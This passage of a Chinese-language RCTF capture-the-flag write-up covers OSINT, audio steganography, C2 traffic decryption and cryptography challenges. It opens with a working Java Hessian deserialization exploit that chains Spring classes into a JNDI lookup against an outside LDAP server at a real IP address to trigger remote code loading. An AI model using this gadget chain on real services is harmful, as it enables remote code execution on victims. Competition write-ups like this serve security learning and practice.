getAliases
(
String
 name
)
 
{

 
return
 
new
 
String
[
0
]
;

 
}

 
private
 
<
T
>
 
T
 
doGetSingleton
(
String
 name
,
 
@Nullable
 
Class
<
T
>
 requiredType
)
 
throws
 
NamingException
 
{

 
synchronized
(
this
.
singletonObjects
)
 
{

 
Object
 singleton 
=
 
this
.
singletonObjects
.
get
(
name
)
;

 
if
 
(
singleton 
!=
 
null
)
 
{

 
if
 
(
requiredType 
!=
 
null
 
&&
 
!
requiredType
.
isInstance
(
singleton
)
)
 
{

 
throw
 
new
 
TypeMismatchNamingException
(
this
.
convertJndiName
(
name
)
,
 requiredType
,
 singleton
.
getClass
(
)
)
;

 
}
 
else
 
{

 
return
 
(
T
)
singleton
;

 
}

 
}
 
else
 
{

 
T
 jndiObject 
=
 
(
T
)
this
.
lookup
(
name
,
 requiredType
)
;

 
this
.
singletonObjects
.
put
(
name
,
 jndiObject
)
;

 
return
 jndiObject
;

 
}

 
}

 
}

 
private
 
Class
<
?
>
 
doGetType
(
String
 name
)
 
throws
 
NamingException
 
{

 
if
 
(
this
.
isSingleton
(
name
)
)
 
{

 
return
 
this
.
doGetSingleton
(
name
,
 
(
Class
)
null
)
.
getClass
(
)
;

 
}
 
else
 
{

 
synchronized
(
this
.
resourceTypes
)
 
{

 
Class
<
?
>
 type 
=
 
(
Class
)
this
.
resourceTypes
.
get
(
name
)
;

 
if
 
(
type 
==
 
null
)
 
{

 type 
=
 
this
.
lookup
(
name
,
 
(
Class
)
null
)
.
getClass
(
)
;

 
this
.
resourceTypes
.
put
(
name
,
 type
)
;

 
}

 
return
 type
;

 
}

 
}

 
}

}
```

可以触发jndi，后面就是jdk原生反序列化的事情，走pojonode->spring aop->templatesImpl的事情了

```java
package
 
org
.
example
;

import
 
com
.
rctf
.
server
.
tool
.
Maybe
;

import
 
org
.
springframework
.
jndi
.
support
.
SimpleJndiBeanFactory
;

import
 
sun
.
misc
.
Unsafe
;

import
 
ysomap
.
core
.
util
.
ReflectionHelper
;

import
 
java
.
lang
.
reflect
.
Constructor
;

import
 
java
.
lang
.
reflect
.
Field
;

import
 
java
.
lang
.
reflect
.
InvocationHandler
;

import
 
java
.
lang
.
reflect
.
Proxy
;

import
 
java
.
security
.
SignedObject
;

import
 
java
.
util
.
HashMap
;

import
 
java
.
util
.
Map
;

import
 
java
.
util
.
TreeMap
;

import
 
java
.
util
.
TreeSet
;

public
 
class
 
Exp
 
{

 
public
 
static
 
void
 
main
(
String
[
]
 args
)
 
throws
 
Exception
{

 
Field
 theUnsafe 
=
 
Unsafe
.
class
.
getDeclaredField
(
"theUnsafe"
)
;

 theUnsafe
.
setAccessible
(
true
)
;

 
Unsafe
 unsafe 
=
 
(
Unsafe
)
 theUnsafe
.
get
(
null
)
;

 
Class
<
?
>
 name 
=
 
Class
.
forName
(
"org.springframework.beans.factory.config.ObjectFactoryCreatingFactoryBean$TargetBeanObjectFactory"
)
;

 
Object
 o1 
=
 unsafe
.
allocateInstance
(
name
)
;

 
SimpleJndiBeanFactory
 simpleJndiBeanFactory 
=
 
new
 
SimpleJndiBeanFactory
(
)
;

 unsafe
.
getAndSetObject
(
o1
,
unsafe
.
objectFieldOffset
(
name
.
getDeclaredField
(
"beanFactory"
)
)
,
simpleJndiBeanFactory
)
;

 unsafe
.
getAndSetObject
(
o1
,
unsafe
.
objectFieldOffset
(
name
.
getDeclaredField
(
"targetBeanName"
)
)
,
"ldap://112.124.59.213:50389/a1ab9c"
)
;

 
InvocationHandler
 o 
=
 
(
InvocationHandler
)
 unsafe
.
allocateInstance
(
Class
.
forName
(
"org.springframework.beans.factory.support.AutowireUtils$ObjectFactoryDelegatingInvocationHandler"
)
)
;

 
long
 objectFactory 
=
 unsafe
.
objectFieldOffset
(
Class
.
forName
(
"org.springframework.beans.factory.support.AutowireUtils$ObjectFactoryDelegatingInvocationHandler"
)
.
getDeclaredField
(
"objectFactory"
)
)
;

 unsafe
.
getAndSetObject
(
o
,
objectFactory
,
o1
)
;

 
Maybe
 maybe 
=
 
new
 
Maybe
(
o
)
;

 
TreeSet
 treeSet 
=
 
makeTreeSet
(
maybe
,
 maybe
)
;

 
String
 serialize 
=
 
HessianFactory
.
serialize
(
treeSet
)
;

 
System
.
out
.
println
(
serialize
)
;

// HessianFactory.deserialize(serialize);

 
}

 
public
 
static
 
TreeSet
 
makeTreeSet
(
Object
 v1
,
 
Object
 v2
)
 
throws
 
Exception
 
{

 
TreeMap
<
Object
,
Object
>
 m 
=
 
new
 
TreeMap
<
>
(
)
;

 
ReflectionHelper
.
setFieldValue
(
m
,
 
"size"
,
 
2
)
;

 
ReflectionHelper
.
setFieldValue
(
m
,
 
"modCount"
,
 
2
)
;

 
Class
<
?
>
 nodeC 
=
 
Class
.
forName
(
"java.util.TreeMap$Entry"
)
;

 
Constructor
 nodeCons 
=
 nodeC
.
getDeclaredConstructor
(
Object
.
class
,
 
Object
.
class
,
 nodeC
)
;

 
ReflectionHelper
.
setAccessible
(
nodeCons
)
;

 
Object
 node 
=
 nodeCons
.
newInstance
(
v1
,
 
new
 
Object
[
0
]
,
 
null
)
;

 
Object
 right 
=
 nodeCons
.
newInstance
(
v2
,
 
new
 
Object
[
0
]
,
 node
)
;

 
ReflectionHelper
.
setFieldValue
(
node
,
 
"right"
,
 right
)
;

 
ReflectionHelper
.
setFieldValue
(
m
,
 
"root"
,
 node
)
;

 
TreeSet
 set 
=
 
new
 
TreeSet
(
)
;

 
ReflectionHelper
.
setFieldValue
(
set
,
 
"m"
,
 m
)
;

 
return
 set
;

 
}

}
```

## Misc

### Speak Softly Love

```python
1
.
8ssDGBTssUI

2
.
r178

3
.
https
:
//
mateusz
.
viste
.
fr
/
mateusz
.
ogg

4
.
16TofYbGd86C7S6JuAuhGkX4fbmC9QtzwT
```

第一问

根据视频试图先找到电脑型号，然后结合关键词music，youtube搜索找到这个。

```python
8ssDGBTssUI
```

第二问

查找DOSmid

```python
https
:
//
www
.
vogons
.
org
/
viewtopic
.
php?t
=
44947
```

先找到关于这个的大致信息

使用的svn

```bash
svn co svn://svn.mateusz.fr/dosmid dosmid-svn
```

然后基于上述关键词去查找

```bash
root@DESKTOP-LV8V93U:/home/2025RCTF/dosmid-svn
# svn log -r 200:350 | egrep -i "playlist|m3u|freeze|empty|loop|soft"

freezed v0.9 to tags
freezed v0.9.1 to tags
sequential playing of playlists, inspired by a patch proposed by Graham Wiseman
freezed v0.9.2 into tags
freezed v0.9.3 to tags
m3u playlist uses fio calls instead of fopen
(
)
 and friends
fix: /random was always playing first song of the m3u list, now it is random from the start
fixed playlist gap delay computation 
(
fixed /delay behavior, too
)

freezed v0.9.4 to tags
freezed v0.9.5 to tags
root@DESKTOP-LV8V93U:/home/2025RCTF/dosmid-svn
# svn log -r 1:200 | egrep -i "playlist|m3u|freeze|empty|loop|soft"

do
 not freeze when no MPU401 is responding
setting volume 
in
 software again, reinstated default 
delay
=
2ms, improved keyboard reaction 
times
 and adjusted documentation
added INT28h powersaving during idle loops
detecting when a playlist is passed on command-line 
(
but no m3u support yet
)

first semi-experimental M3U support
freezed v0.6 into tags
freezed v0.6.1 into tags
freezed v0.7 
in
 tags
freezed v0.8 into tags
added an empty and self-documented configuration 
file

2s silence gap is inserted only 
in
 playlist mode 
(
no reason to 
wait
 2s 
for
 a single 
file
)

fixed freezing when fed with an empty playlist

if
 too many 
'soft'
 errors occur 
in
 a row, dosmid aborts 
(
protects against 
'soft errors loops'
, typically with playlist filled with non-existing files
)

add
 a note about empty titles, when no textual data could be found 
in
 the midi 
file

ignore leading empty title lines
freezed v0.9 to tags
root@DESKTOP-LV8V93U:/home/2025RCTF/dosmid-svn
# svn log -r 1:200 | grep -n "soft"

260
:setting volume 
in
 software again, reinstated default 
delay
=
2ms, improved keyboard reaction 
times
 and adjusted documentation

712
:if too many 
'soft'
 errors occur 
in
 a row, dosmid aborts 
(
protects against 
'soft errors loops'
, typically with playlist filled with non-existing files
)

root@DESKTOP-LV8V93U:/home/2025RCTF/dosmid-svn
# svn log -r 1:200 | sed -n '710,720p'

r178 
|
 mv_fox 
|
 
2016
-05-09 01:21:38 +0800 
(
Mon, 09 May 
2016
)
 
|
 
1
 line

if
 too many 
'soft'
 errors occur 
in
 a row, dosmid aborts 
(
protects against 
'soft errors loops'
, typically with playlist filled with non-existing files
)

------------------------------------------------------------------------
r179 
|
 mv_fox 
|
 
2016
-05-09 01:25:49 +0800 
(
Mon, 09 May 
2016
)
 
|
 
1
 line

replaced sleep
(
)
 calls with equivalent udelay
(
)
 calls 
(
makes the binary 
128
 bytes lighter
)

------------------------------------------------------------------------
r180 
|
 mv_fox 
|
 
2016
-05-10 02:04:00 +0800 
(
Tue, 
10
 May 
2016
)
 
|
 
1
 line

fetching 
more
 textual data from MIDI files 
(
text events, tracks titles, marker events
..
.
)
 and displaying it on a little scrolling window
```

可以锁定在r178-180，然后试r178就直接对了

```python
r178
```

第三问

根据评论区找到主页

```python
主页里
想联系我吗？我的电子邮件地址与此网页的地址几乎相同（firstname@lastname
.
fr）。
令人惊讶的是，很多人难以念出我的名字，所以这里附上我的名字（图片来自 Wikimedia）。
https
:
//
mateusz
.
viste
.
fr
/
mateusz
.
ogg
```

第四问

在主页发现了

```python
gopher
:
//
gopher
.
viste
.
fr
```

在26里找到了

```python
16TofYbGd86C7S6JuAuhGkX4fbmC9QtzwT
```

### The Alchemist’s Cage

### Wanna Feel Love

Challenge 1

She only wanted to sing, but her voice was hidden in silence. What is this email trying to tell you? Look beyond what you hear — seek the whispers in the shadows, the comments that were never meant to be seen.

邮件隐写

```bash
https://www.spammimic.com
```

```python
Don
't just listen to the sound; this file is hiding an '
old relic
.
' Try looking for the '
comments
' that the player isn'
t supposed to see
.
```

Challenge 2

She wants to tell you something, encoded in melodies. Within the digital symphony, her true voice emerges. What is the hidden message found in the XM file? The words she longed to sing, the feeling she wanted to share.

然后下载openmpt

评论和乐曲名有提示

```python
#!/usr/bin/env python3

# -*- coding: utf-8 -*-

"""
Decode hidden message from feel.wav binary-bar waveform.
Expected output: I Feel Fantastic heyheyhey
"""

import
 numpy 
as
 np

from
 scipy
.
io 
import
 wavfile

def
 
read_mono_pcm
(
path
:
 
str
)
:

 rate
,
 data 
=
 wavfile
.
read
(
path
)

 data 
=
 data
.
astype
(
float
)

 
if
 data
.
ndim 
>
 
1
:
 
# 立体声只取一个声道

 data 
=
 data
[
:
,
 
0
]

 
return
 rate
,
 data

def
 
compute_envelope
(
data
:
 np
.
ndarray
,
 window_size
:
 
int
 
=
 
100
)
 
-
>
 np
.
ndarray
:

 
"""对绝对值做滑动平均，得到能量包络"""

 abs_data 
=
 np
.
abs
(
data
)

 n 
=
 
len
(
abs_data
)
 
//
 window_size 
*
 window_size
 reshaped 
=
 abs_data
[
:
n
]
.
reshape
(
-
1
,
 window_size
)

 env 
=
 reshaped
.
mean
(
axis
=
1
)

 
return
 env

def
 
binarize_envelope
(
env
:
 np
.
ndarray
)
 
-
>
 np
.
ndarray
:

 
"""根据能量双峰分布自动求阈值，得到 0/1 序列"""

 median_env 
=
 np
.
median
(
env
)

 low_level 
=
 np
.
median
(
env
[
env 
<
 median_env
]
)

 high_level 
=
 np
.
median
(
env
[
env 
>
 median_env
]
)

 threshold 
=
 
(
low_level 
+
 high_level
)
 
/
 
2.0

 bits_raw 
=
 
(
env 
>
 threshold
)
.
astype
(
int
)

 
return
 bits_raw

def
 
run_length_encode
(
bits
:
 np
.
ndarray
)
:

 runs 
=
 
[
]

 current 
=
 bits
[
0
]

 length 
=
 
1

 
for
 b 
in
 bits
[
1
:
]
:

 
if
 b 
==
 current
:

 length 
+=
 
1

 
else
:

 runs
.
append
(
(
current
,
 length
)
)

 current 
=
 b
 length 
=
 
1

 runs
.
append
(
(
current
,
 length
)
)

 
return
 runs

def
 
expand_runs_to_bits
(
runs
)
:

 
"""
 每一串 0/1 在时间上会持续若干个“单位长度”，
 大部分长度约是 22 的倍数，这里固定 base_unit = 22，
 再按 round(length / base_unit) 还原成重复 bit。
 """

 base_unit 
=
 
22.0
 
# 针对 feel.wav 这题是固定的

 bit_list 
=
 
[
]

 
for
 v
,
 l 
in
 runs
:

 n 
=
 
int
(
round
(
l 
/
 base_unit
)
)

 
if
 n 
<=
 
0
:

 n 
=
 
1

 bit_list
.
extend
(
[
v
]
 
*
 n
)

 
return
 bit_list

def
 
bits_to_ascii
(
bit_list
)
:

 bitstr 
=
 
""
.
join
(
str
(
b
)
 
for
 b 
in
 bit_list
)

 bitstr 
=
 bitstr
[
:
 
len
(
bitstr
)
 
//
 
8
 
*
 
8
]
 
# 截断到 8 的倍数

 bytes_vals 
=
 
[
int
(
bitstr
[
i 
:
 i 
+
 
8
]
,
 
2
)
 
for
 i 
in
 
range
(
0
,
 
len
(
bitstr
)
,
 
8
)
]

 msg 
=
 
""
.
join
(
chr
(
b
)
 
for
 b 
in
 bytes_vals
)

 
return
 msg
,
 bytes_vals
,
 bitstr

def
 
decode_hidden_message
(
path
:
 
str
)
:

 rate
,
 data 
=
 read_mono_pcm
(
path
)

 env 
=
 compute_envelope
(
data
,
 window_size
=
100
)

 bits_raw 
=
 binarize_envelope
(
env
)

 runs 
=
 run_length_encode
(
bits_raw
)

 bit_list 
=
 expand_runs_to_bits
(
runs
)

 msg
,
 bytes_vals
,
 bitstr 
=
 bits_to_ascii
(
bit_list
)

 
return
 msg
,
 bytes_vals
,
 bitstr

if
 __name__ 
==
 
"__main__"
:

 
# 把这里改成你的文件名（与脚本在同一路径下）

 wav_path 
=
 
"feel.wav"

 msg
,
 bytes_vals
,
 bitstr 
=
 decode_hidden_message
(
wav_path
)

 
print
(
"Decoded bytes:"
,
 bytes_vals
)

 
print
(
"Decoded message:"
)

 
print
(
msg
)
```

```python
I Feel Fantastic heyheyhey
```

Challenge 3

She just feels love, and her legend once spread across YouTube. Her song touched hearts, but the original video on the YouTube platform has been removed — deleted, re-uploaded, distorted, like memories fading with time. Through the fragments of public records, find where her voice first echoed: the original video ID, upload date (YYYY-MM-DD), and the one who first shared her song.

在网络存档上找到原视频

```python
https
:
//
archive
.
org
/
details
/
youtube
-
rLy
-
AwdCOmI
```

```python
rLy
-
AwdCOmI
Creepyblog

2009
-
04
-
15
```

Challenge 4

Her creator captured her voice, preserved in a 15-minute audio/video DVD. She only wanted to sing, and he gave her that chance. If you wish to purchase her album, to hear her songs of love, which link should you visit? After purchasing, who is the sender? And what is the actual creation year when these musical compositions first came to life?

查找购买，基本AI就能出

```python
https
:
//
androidworld
.
com
/
prod68
.
htm
Chris Willis

2004
```

Challenge 5

本题也是基本AI出的，多提示词几次，就会给出下面这个，但是有个坑点

john-louis-bergeron和john_louis-bergeron都会导航到那个网站，但是交后面那个是错误，因为这个卡住了，错失三血

```python
https
:
//
www
.
findagrave
.
com
/
memorial
/
63520325
/
john
-
louis
-
bergeron
```

### Signin

直接看网页源代码。

发现100分就有flag了

### Shadows of Asgard

是一个C2流量分析。

先找到C2上线的包

发现直接给aeskey和iv了。让ai搓了个脚本，成功解密data。

```python
import
 base64
,
 json

from
 Crypto
.
Cipher 
import
 AES

aesKey_b64 
=
 
"WzUsMTM5LDI0NSwyMjAsMjMxLDQ2LDIzNCwxNDYsMjQ4LDIxMSwyLDIxMywyLDE2NSw5OCwxMTgsMTAzLDE2MiwzLDE1MCw0LDUzLDE3OSwxOTQsODQsMjA3LDQ1LDI0NSw4OCwxNzksMTkzLDEwMV0="

aesIV_b64 
=
 
"WzEyNCwyMzIsMjU0LDE5LDI1MCw0OSw1MCw4MywyMjksMjQ0LDI4LDIyMiw4MywzMywyMDIsNl0="

data_b64 
=
 
"N2M3N2ZlN2ExYTdhZGMxY2E3MmZhMzY4MzgxMjUxMjQ5ZDZlYjAwNDQwZWJhYmQ2ZDc4MTVkMjE2OTVmMjAwNzRkY2JmYjgwYmExZTVjMjc5ZWY1NzZhNTQxMTU2YTQxZGI0NjQ3MGNlYTIzMDVkOTFlNDcxN2MyMTljNGQwNWJhYjRlMGQ5Zjg1MTA5MDNmZGQyNTM1M2ZjODI5NmY3MjgxYTEyODNkODIzMDQ1Y2NkYTI4MDI3OTc2NTljNzUzNzI0M2U0MmRhMTQ4MGY4ZDg0ZWQ2YTRjMDA1MjUyNWRjYWIwMDk2M2MyODA1MGJmNTEzNjA2NzNhODdiOTNiZDg1NTNkNWU3NDMzMjk3YmRkNTRiOTQyMjJjZDUzMzg3NzIwMmYwNTU0MDNiMjRlODU5NzkwY2Q5MzliYTZjNGVmMDNjMTkzYTU0Zjc3NTUyY2MyYzJhOThlMmI3NDhmZWViZGY0ZDc5YTM5YzBkZGFlZjUyMzVmZjY4YWYxM2Y0NjFiYTkzMTAwMjhhODY3NWEzOGNiNGU3MTc0YmY1Y2QwYzY4YzdiOGE5NjczMGNlMTEyMGJjNWRjNWQ3ZDNiNGY0NTkxMzc1MGRiNzJiZjQ3NzU5YWQwNGRiOWQxYTBlYjlhMzRmOGZlNDZmMDM5OGI1YWI5YWMzMDBiZTlkNmU1MTA4ZTM1ZWQ2YTRiYTA1MTJmNjJkMjM1YTc1YzQyMTc2MGFkOWNlZWU3YWYyYjM4OTk1MjYxZGJkY2E1NDZk=="

data_hex 
=
 base64
.
b64decode
(
data_b64
)
.
decode
(
)

# 1. Base64 decode

key_list 
=
 json
.
loads
(
base64
.
b64decode
(
aesKey_b64
)
.
decode
(
)
)

iv_list 
=
 json
.
loads
(
base64
.
b64decode
(
aesIV_b64
)
.
decode
(
)
)

# 2. Convert to bytes

key_bytes 
=
 
bytes
(
key_list
)

iv_bytes 
=
 
bytes
(
iv_list
)

# 3. data hex → bytes

cipher_bytes 
=
 
bytes
.
fromhex
(
data_hex
)

# 4. AES-CBC decrypt

cipher 
=
 AES
.
new
(
key_bytes
,
 AES
.
MODE_CBC
,
 iv_bytes
)

plaintext 
=
 cipher
.
decrypt
(
cipher_bytes
)

# 5. remove PKCS7 padding

pad 
=
 plaintext
[
-
1
]

plaintext 
=
 plaintext
[
:
-
pad
]

print
(
plaintext
.
decode
(
errors
=
"ignore"
)
)
```

第一问结果

解上线请求得第二问结果

第三问这里说命令隐藏在图像中

而且流量包里面频繁请求了logo.png，导出来看一下发现的确有base64在里面

得到第三问答案

第四问

第五问结果

RCTF{they always say Raven is inauspicious}

五问回答之后就得到flag了。

## Crypto

### suanp01y

加密流程：

环： ，其中

环： ，其中

多项式生成：随机生成两个 41-稀疏、次数 的多项式

多项式生成：随机生成两个 41-稀疏、次数 的多项式

平移变换： ， （ 为随机平移量）

平移变换： ， （ 为随机平移量）

输出内容： （环内除法） 然后就是AES的CTR模式加密

输出内容：

（环内除法）

然后就是AES的CTR模式加密

将 hint写成代数形式：

记 ，则：

真正短的有理分式是 ，其分子分母满足：

均为 41-稀疏多项式

对每个 计算：

此时：

当 时， ，可通过多项式有理重构从 中恢复 。

有理重构恢复 后，枚举所有平移 ，生成

每次计算 作为 AES 密钥，用 CTR 模式解密密文，匹配 RCTF{…}即可

EXP:

```python
from
 sage
.
all
 
import
 
*

from
 Crypto
.
Cipher 
import
 AES

from
 hashlib 
import
 md5

r
,
 d 
=
 
16381
,
 
41

R
.
<
x
>
 
=
 GF
(
2
)
[
]

S
.
<
X
>
 
=
 R
.
quotient
(
x
^
r 
-
 
1
)

M 
=
 x
^
r 
-
 
1

BMAX 
=
 r
//
3
 
nonce 
=
 
b"suanp01y"

line1
,
 line2 
=
 
open
(
"output.txt"
,
"r"
)
.
read
(
)
.
splitlines
(
)

Hstr 
=
 line1
.
split
(
"="
,
1
)
[
1
]
.
strip
(
)
 
H 
=
 S
(
Hstr
)
 
ct 
=
 
bytes
.
fromhex
(
line2
.
strip
(
)
)

def
 
wt_R
(
poly_R
)
:

 
return
 
sum
(
int
(
c
)
 
for
 c 
in
 poly_R
.
list
(
)
)
 

def
 
eea_ratrec
(
F_R
,
 M_R
,
 B
)
:

 r0
,
 r1 
=
 M_R
,
 F_R
 s0
,
 s1 
=
 R
(
1
)
,
 R
(
0
)

 t0
,
 t1 
=
 R
(
0
)
,
 R
(
1
)

 
def
 
try_pair
(
A
,
 B
)
:

 
if
 A 
and
 B 
and
 A
.
degree
(
)
 
<=
 BMAX 
and
 B
.
degree
(
)
 
<=
 BMAX
:

 A
,
 B 
=
 A
.
monic
(
)
,
 B
.
monic
(
)

 
if
 
(
(
F_R
*
B 
-
 A
)
 
%
 M_R
)
 
==
 
0
:

 
return
 A
,
 B
 
return
 
None

 cand 
=
 try_pair
(
r1
,
 t1
)

 
if
 cand
:
 
return
 cand
 
while
 r1 
!=
 
0
:

 q
,
 r2 
=
 r0
.
quo_rem
(
r1
)

 r0
,
 r1 
=
 r1
,
 r2
 s0
,
 s1 
=
 s1
,
 s0 
-
 q
*
s1
 t0
,
 t1 
=
 t1
,
 t0 
-
 q
*
t1

 cand 
=
 try_pair
(
r0
,
 t0
)

 
if
 cand
:
 
return
 cand
 cand 
=
 try_pair
(
r1
,
 t1
)

 
if
 cand
:
 
return
 cand

 
raise
 RuntimeError
(
"no bounded solution"
)

t0_R 
=
 t1_R 
=
 
None

good_delta 
=
 
None

for
 delta 
in
 
range
(
r
)
:

 H_delta 
=
 S
(
X
^
delta
)
 
*
 H
 F_delta 
=
 H_delta
.
lift
(
)

 
try
:

 A
,
 B 
=
 eea_ratrec
(
F_delta
,
 M
,
 BMAX
)

 
except
 RuntimeError
:

 
continue

 
if
 wt_R
(
B
)
 
==
 d 
or
 wt_R
(
A
)
 
==
 d
:

 t0_R
,
 t1_R 
=
 
(
B
,
 A
)
 
if
 wt_R
(
B
)
 
==
 d 
else
 
(
A
,
 B
)

 good_delta 
=
 delta
 
print
(
f"[+] 找到可重构的 δ = 
{
delta
}
 ，wt(t0)=
{
wt_R
(
t0_R
)
}
, wt(t1)=
{
wt_R
(
t1_R
)
}
"
)

 
break

if
 t0_R 
is
 
None
:

 
raise
 SystemExit
(
"[-] 遍历 δ 未能重构到 41-稀疏分母"
)

def
 
decrypt_try
(
h0_S
)
:

 key 
=
 md5
(
str
(
h0_S
)
.
encode
(
)
)
.
digest
(
)

 
return
 AES
.
new
(
key
=
key
,
 nonce
=
nonce
,
 mode
=
AES
.
MODE_CTR
)
.
decrypt
(
ct
)

t0_S 
=
 S
(
t0_R
)

flag 
=
 
None

for
 k 
in
 
range
(
r
)
:

 h0 
=
 S
(
X
^
k
)
 
*
 t0_S
 pt 
=
 decrypt_try
(
h0
)

 
if
 pt
.
startswith
(
b"RCTF{"
)
 
and
 pt
.
rstrip
(
)
.
endswith
(
b"}"
)
 
and
 
all
(
32
 
<=
 b 
<=
 
126
 
for
 b 
in
 pt
)
:

 flag 
=
 pt
.
decode
(
)

 
print
(
"[+] FOUND flag:"
,
 flag
)

 
break

"""
[+] 找到可重构的 δ = 12921 ，wt(t0)=41, wt(t1)=41
[+] FOUND flag: RCTF{i_just_h0pe_ChatGPT_doesnt_inst@ntly_so1ve_thi5_one.}
"""
```

### ReParing

题目基于 BLS12-381 配对的加密系统，服务端通过 Rust + arkworks 实现

这是一个 ElGamal 结构，可以被重随机化，而题目又给了我们一个“解密后 KDF(key) 的 oracle”。

我们选任意 ，定义新的密文：

原来随机数是 ： ， ；

现在变成 ： ， ；

同样从 调整为 。

对
